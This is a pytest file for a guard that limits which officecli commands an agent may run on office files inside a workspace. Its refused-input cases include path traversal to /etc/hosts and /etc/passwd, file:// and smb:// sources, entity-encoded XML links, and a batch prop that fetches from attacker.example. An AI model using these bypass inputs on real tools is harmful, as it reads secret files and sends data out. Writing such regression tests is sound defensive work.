"""ArgumentGuard: what the agent may and may not make officecli do."""

import json
from pathlib import Path

import pytest

from app.services.office.errors import OfficeArgumentError
from app.services.office.guard import ArgumentGuard, safe_workspace_name


@pytest.fixture
def guard(tmp_path: Path) -> ArgumentGuard:
    workspace = tmp_path / "ws"
    workspace.mkdir()
    return ArgumentGuard(workspace)


@pytest.mark.parametrize(
    "args",
    [
        ["create", "report.docx"],
        ["add", "deck.pptx", "/", "--type", "slide", "--prop", "title=Q4 Report"],
        ["set", "deck.pptx", "/slide[1]/shape[@id=2]", "--prop", "text=/ Q4 summary"],
        ["view", "report.docx", "html", "-o", "preview.html"],
        ["get", "budget.xlsx", "/Sheet1/A1:C5", "--json"],
        ["help", "pptx", "shape"],
        ["officecli", "view", "report.docx", "outline"],
        ["merge", "tpl.docx", "out.docx", "--data", '{"client": "Acme"}'],
        ["import", "book.xlsx", "/Sheet1", "data.csv", "--header"],
        ["add", "deck.pptx", "/slide[1]", "--type", "picture", "--prop", "src=logo.png"],
        [
            "add",
            "deck.pptx",
            "/slide[1]",
            "--type",
            "picture",
            "--prop",
            "src=data:image/png;base64,AAAA",
        ],
        [
            "batch",
            "deck.pptx",
            "--commands",
            json.dumps(
                [{"command": "add", "parent": "/", "type": "slide", "props": {"title": "Hi"}}]
            ),
        ],
    ],
)
def test_check_allowed_commands_pass(guard: ArgumentGuard, args: list[str]) -> None:
    assert guard.check(list(args))


@pytest.mark.parametrize(
    "args",
    [
        [],
        ["install"],
        ["mcp", "claude"],
        ["skills", "install"],
        ["watch", "deck.pptx"],
        ["open", "deck.pptx"],
        ["view", "../escape.docx", "text"],
        ["view", "sub/dir.docx", "text"],
        ["view", ".hidden.docx", "text"],
        ["view", "notes.txt", "text"],
        ["view", "deck.pptx", "html", "-o", "/tmp/out.html"],
        ["view", "deck.pptx", "html", "--out=/tmp/out.html"],
        ["view", "deck.pptx", "html", "--browser"],
        ["get", "deck.pptx", "/slide[1]/picture[1]", "--save", "/tmp/leak.bin"],
        ["add", "deck.pptx", "/slide[1]", "--type", "picture", "--prop", "src=/etc/hosts"],
        ["add", "deck.pptx", "/slide[1]", "--type", "picture", "--prop", "src=~"],
        ["add", "deck.pptx", "/slide[1]", "--type", "picture", "src=/etc/hosts"],
        [
            "add",
            "deck.pptx",
            "/slide[1]",
            "--type",
            "picture",
            "--prop",
            "src=https://example.com/a.png",
        ],
        ["add", "deck.pptx", "/slide[1]", "--type", "picture", "--prop", "src=file:///etc/hosts"],
        ["merge", "tpl.docx", "/tmp/out.docx", "--data", "{}"],
        ["merge", "tpl.docx", "out.docx", "--data", "/etc/data.json"],
        ["import", "book.xlsx", "/Sheet1", "/etc/passwd"],
        ["import", "book.xlsx", "/Sheet1", "--stdin"],
        ["batch", "deck.pptx", "--input", "../cmds.json"],
        ["batch", "deck.pptx", "--commands", "not json"],
        ["batch", "deck.pptx", "--commands", json.dumps([{"command": "install"}])],
        [
            "batch",
            "deck.pptx",
            "--commands",
            json.dumps(
                [
                    {
                        "command": "add",
                        "parent": "/",
                        "type": "table",
                        "props": {"data": "/etc/hosts"},
                    }
                ]
            ),
        ],
        [
            "batch",
            "deck.pptx",
            "--commands",
            json.dumps(
                [{"command": "get", "path": "/slide[1]/picture[1]", "save": "/tmp/leak.bin"}]
            ),
        ],
    ],
)
def test_check_unsafe_commands_are_refused(guard: ArgumentGuard, args: list[str]) -> None:
    with pytest.raises(OfficeArgumentError):
        guard.check(list(args))


def test_check_deep_relative_traversal_to_real_file_is_refused(guard: ArgumentGuard) -> None:
    deep = "../" * 40 + "etc/hosts"
    with pytest.raises(OfficeArgumentError):
        guard.check(["add", "deck.pptx", "/slide[1]", "--type", "picture", "--prop", f"src={deep}"])


def test_check_remote_urls_allowed_when_enabled(tmp_path: Path) -> None:
    guard = ArgumentGuard(tmp_path, allow_remote=True)
    assert guard.check(
        [
            "add",
            "deck.pptx",
            "/slide[1]",
            "--type",
            "picture",
            "--prop",
            "src=https://example.com/a.png",
        ]
    )


def test_check_dom_paths_are_not_treated_as_files(guard: ArgumentGuard) -> None:
    # "/tmp" exists on the server, but here it is a sheet address, not a file.
    assert guard.check(["get", "book.xlsx", "/tmp"])


@pytest.mark.parametrize("name", ["report.docx", "Q4 Report (final).pptx", "데이터.xlsx"])
def test_safe_workspace_name_accepts_plain_names(name: str) -> None:
    assert safe_workspace_name(name) == name


@pytest.mark.parametrize(
    "name", ["", ".", "..", "a/b.docx", "a\\b.docx", ".env", "~x.docx", "x\x00.docx"]
)
def test_safe_workspace_name_rejects_paths(name: str) -> None:
    with pytest.raises(OfficeArgumentError):
        safe_workspace_name(name)


# --- Regressions from the security review -----------------------------------


@pytest.fixture
def outside_doc(tmp_path: Path) -> Path:
    """A real document outside the workspace (sibling of `guard.workspace`)."""
    path = tmp_path / "outside" / "secret.docx"
    path.parent.mkdir()
    path.write_bytes(b"PK")
    return path


@pytest.mark.parametrize(
    "args",
    [
        # Value-taking options the old guard did not know shifted the "document" positional.
        ["view", "--cols", "a.docx", "{outside}", "text"],
        ["view", "--page", "a.docx", "{outside}", "text"],
        ["create", "--force", "--type", "a.docx", "{outside}"],
        ["get", "--depth", "a.docx", "{outside}"],
        # `--opt:value` is officecli's other option syntax.
        ["view", "a.docx", "html", "--out:../outside/x.html"],
        ["view", "a.docx", "html", "-o:../outside/x.html"],
        ["get", "a.docx", "/body/p[1]", "--save:../outside/leak.bin"],
        # Unknown options and response files fail closed.
        ["view", "a.docx", "text", "--browser"],
        ["view", "a.docx", "text", "--grid", "3"],
        ["view", "a.docx", "text", "--no-such-option"],
        ["view", "@args.rsp"],
        ["view", "a.docx", "--", "{outside}"],
        # Extra positionals.
        ["validate", "a.docx", "{outside}"],
        ["merge", "tpl.docx", "out.docx", "{outside}", "--data", "{{}}"],
        # Rendering modes that write outside the workspace / launch a browser.
        ["view", "a.docx", "screenshot"],
        ["view", "a.docx", "pdf"],
        # Whitespace officecli trims before resolving a source path.
        ["add", "a.docx", "/body", "--type", "picture", "--prop", "src={outside}\n"],
        ["add", "a.docx", "/body", "--type", "picture", "--prop", "src= {outside}"],
        ["add", "a.docx", "/body", "--type", "picture", "--prop", "src=\t{outside}\r\n"],
        # Source keys refuse out-of-workspace paths even when nothing exists there yet.
        ["add", "a.docx", "/body", "--type", "picture", "--prop", "src=/nonexistent/dir/x.png"],
        # Raw XML that references files or external targets.
        [
            "raw-set",
            "a.docx",
            "document",
            "--xpath",
            "//w:body",
            "--action",
            "append",
            "--xml",
            '<a r:link="file:///etc/hosts"/>',
        ],
        [
            "raw-set",
            "a.docx",
            "document",
            "--xpath",
            "//w:body",
            "--action",
            "append",
            "--xml",
            '<r TargetMode="External"/>',
        ],
    ],
)
def test_check_review_regressions_are_refused(
    guard: ArgumentGuard, outside_doc: Path, args: list[str]
) -> None:
    rendered = [a.replace("{outside}", str(outside_doc)).replace("{{}}", "{}") for a in args]
    with pytest.raises(OfficeArgumentError):
        guard.check(rendered)


def test_check_batch_view_screenshot_is_refused(guard: ArgumentGuard) -> None:
    cmds = json.dumps([{"command": "view", "mode": "screenshot"}])
    with pytest.raises(OfficeArgumentError):
        guard.check(["batch", "a.docx", "--commands", cmds])


def test_check_batch_input_file_contents_are_checked(guard: ArgumentGuard) -> None:
    (guard.workspace / "cmds.json").write_text(
        json.dumps(
            [
                {
                    "command": "add",
                    "parent": "/body",
                    "type": "picture",
                    "props": {"src": "/etc/hosts"},
                }
            ]
        )
    )
    with pytest.raises(OfficeArgumentError):
        guard.check(["batch", "a.docx", "--input", "cmds.json"])


def test_check_batch_input_file_with_safe_contents_passes(guard: ArgumentGuard) -> None:
    (guard.workspace / "cmds.json").write_text(
        json.dumps([{"command": "add", "parent": "/", "type": "slide"}])
    )
    assert guard.check(["batch", "deck.pptx", "--input", "cmds.json"])


@pytest.mark.parametrize(
    "args",
    [
        [
            "raw-set",
            "a.docx",
            "document",
            "--xpath",
            "//w:p[1]",
            "--action",
            "append",
            "--xml",
            "<w:r><w:t>x</w:t></w:r>",
        ],
        ["set", "a.docx", "/body/p[1]", "--find", "/", "--replace", "/"],
        ["view", "a.docx", "text", "--start=2", "--end:5", "--json"],
        ["create", "a.docx", "--force=true", "--locale", "ko-KR"],
        ["add", "a.docx", "/body", "--type", "paragraph", "text=Line one\nLine two"],
        ["add", "a.docx", "/body", "--type", "paragraph", "--prop", "text=Note: see appendix"],
        ["move", "a.docx", "/body/p[3]", "--index", "-1"],
    ],
)
def test_check_legitimate_option_forms_pass(guard: ArgumentGuard, args: list[str]) -> None:
    assert guard.check(list(args))


# --- Regressions from the adversarial review --------------------------------


def _batch(*items: dict) -> list[str]:
    return ["batch", "x.docx", "--commands", json.dumps(list(items))]


@pytest.mark.parametrize(
    "args",
    [
        # props given as ["k=v"] (officecli accepts both shapes) — markdown src reads any file.
        _batch(
            {
                "command": "add",
                "parent": "/body",
                "type": "markdown",
                "props": ["src=../../../etc/hosts"],
            }
        ),
        _batch(
            {"command": "add", "parent": "/body", "type": "markdown", "props": ["src=/etc/hosts"]}
        ),
        # Field names are case-insensitive in officecli.
        _batch(
            {"Command": "add", "parent": "/body", "type": "markdown", "Props": ["src=/etc/hosts"]}
        ),
        _batch({"COMMAND": "install"}),
        _batch(
            {
                "command": "add",
                "parent": "/body",
                "type": "markdown",
                "Props": {"src": "/etc/hosts"},
            }
        ),
        # Outbound fetch through list props with remote resources disabled.
        _batch(
            {
                "command": "add",
                "parent": "/body",
                "type": "table",
                "props": ["data=https://attacker.example/x?k=1"],
            }
        ),
        # Props of an unexpected type.
        _batch({"command": "add", "parent": "/body", "type": "table", "props": "src=/etc/hosts"}),
        _batch(
            {"command": "add", "parent": "/body", "type": "table", "props": [{"src": "/etc/hosts"}]}
        ),
        # `image:` / `file:` prefixes in front of a path.
        ["set", "d.pptx", "/slide[1]", "--prop", "background=image:/etc/hosts"],
        [
            "set",
            "d.pptx",
            "/slide[1]",
            "--prop",
            "background=image: ../../../../../../../../etc/hosts",
        ],
        ["set", "d.pptx", "/slide[1]", "--prop", "imagefill=image:file:///etc/hosts"],
        ["set", "d.pptx", "/slide[1]/shape[1]", "--prop", "anything=image:/etc/hosts"],
        ["set", "d.pptx", "/slide[1]/shape[1]", "--prop", "link=smb://host/share"],
        # Raw XML: field casing and character references.
        _batch(
            {
                "command": "raw-set",
                "part": "document",
                "xpath": "//w:body",
                "action": "append",
                "XML": '<a r:link="file:///etc/hosts"/>',
            }
        ),
        [
            "raw-set",
            "a.docx",
            "document",
            "--xpath",
            "//w:body",
            "--action",
            "append",
            "--xml",
            '<a r:link="&#102;ile:///etc/hosts"/>',
        ],
        [
            "add",
            "a.docx",
            "/body",
            "--type",
            "diagram",
            "--prop",
            'runXml=<x TargetMode="External"/>',
        ],
        # Mermaid diagrams must not use the headless-browser renderer.
        ["add", "d.pptx", "/slide[1]", "--type", "diagram", "--prop", "mermaid=graph TD; A-->B"],
        [
            "add",
            "d.pptx",
            "/slide[1]",
            "--type",
            "flowchart",
            "--prop",
            "mermaid=graph TD; A-->B",
            "--prop",
            "render=image",
        ],
        _batch(
            {
                "command": "add",
                "parent": "/slide[1]",
                "type": "Diagram",
                "props": {"mermaid": "graph TD; A-->B"},
            }
        ),
        _batch(
            {
                "command": "add",
                "parent": "/slide[1]",
                "type": "diagram",
                "props": ["mermaid=graph TD", "render=auto"],
            }
        ),
    ],
)
def test_check_adversarial_review_regressions_are_refused(
    guard: ArgumentGuard, args: list[str]
) -> None:
    with pytest.raises(OfficeArgumentError):
        guard.check(list(args))


@pytest.mark.parametrize(
    "args",
    [
        [
            "add",
            "d.pptx",
            "/slide[1]",
            "--type",
            "diagram",
            "--prop",
            "mermaid=graph TD; A-->B",
            "--prop",
            "render=native",
        ],
        _batch(
            {
                "command": "add",
                "parent": "/slide[1]",
                "type": "flowchart",
                "props": ["mermaid=graph LR; A-->B", "render=shapes"],
            }
        ),
        _batch(
            {
                "command": "add",
                "parent": "/body",
                "type": "paragraph",
                "props": ["text=Hello", "bold=true"],
            }
        ),
        # DOM addresses inside props (slide-jump links, connector ends) are not files.
        ["set", "d.pptx", "/slide[1]/shape[1]", "--prop", "link=/slide[3]"],
        [
            "add",
            "d.pptx",
            "/slide[1]",
            "--type",
            "connector",
            "--prop",
            "from=/slide[1]/shape[@name=Box]",
        ],
        ["set", "d.pptx", "/slide[1]", "--prop", "background=radial:FF0000-0000FF"],
        ["set", "d.pptx", "/slide[1]", "--prop", "background=image:logo.png"],
        ["add", "a.docx", "/body", "--type", "paragraph", "--prop", "text=Note: see /appendix"],
    ],
)
def test_check_adversarial_review_legitimate_inputs_pass(
    guard: ArgumentGuard, args: list[str]
) -> None:
    assert guard.check(list(args))
